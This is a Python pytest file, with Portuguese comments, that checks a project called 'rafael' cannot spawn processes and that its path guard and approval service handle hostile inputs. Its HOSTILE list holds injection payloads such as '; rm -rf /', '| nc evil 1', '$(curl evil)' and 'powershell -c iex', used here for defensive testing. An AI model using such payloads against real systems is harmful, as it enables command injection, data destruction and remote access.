"""Garantias de comportamento: nenhum caminho do Rafael cria processos.

A fixture autouse em ``conftest.py`` faz qualquer criação de processo falhar. Aqui
confirmamos que a guarda funciona e exercitamos os fluxos da fundação com entradas hostis.
"""

from __future__ import annotations

import asyncio
import contextlib
import os
import subprocess
from pathlib import Path

import pytest

from rafael.bootstrap import build_context
from rafael.config.settings import Settings
from rafael.core.errors import RafaelError
from rafael.security.paths import PathGuard
from rafael.tools.approvals import ApprovalService

HOSTILE = ["; rm -rf /", "&& shutdown /s", "| nc evil 1", "$(curl evil)", "`whoami`",
           "a\n del *", "powershell -c iex"]


def test_guard_blocks_process_creation() -> None:
    with pytest.raises(AssertionError, match="processo"):
        subprocess.Popen(["echo", "x"])
    with pytest.raises(AssertionError):
        os.system("echo x")


async def test_guard_blocks_async_subprocess() -> None:
    with pytest.raises(AssertionError):
        await asyncio.create_subprocess_shell("echo x")


async def test_hostile_strings_flow_through_foundation_without_execution(
    settings: Settings, tmp_path: Path, approvals: ApprovalService
) -> None:
    root = tmp_path / "root"
    root.mkdir()
    guard = PathGuard({"root": root})
    for text in HOSTILE:
        with contextlib.suppress(RafaelError):
            guard.resolve("root", text)
        await approvals.create(
            session_id="chat_1", user_id="local", tool_name="create_note", tool_version=1,
            arguments={"title": text}, summary=text, effect_class="local_write",
        )
    ctx = build_context(settings, configure_logs=False)
    async with ctx.lifecycle:
        await ctx.sessions.rotate_login_secret()
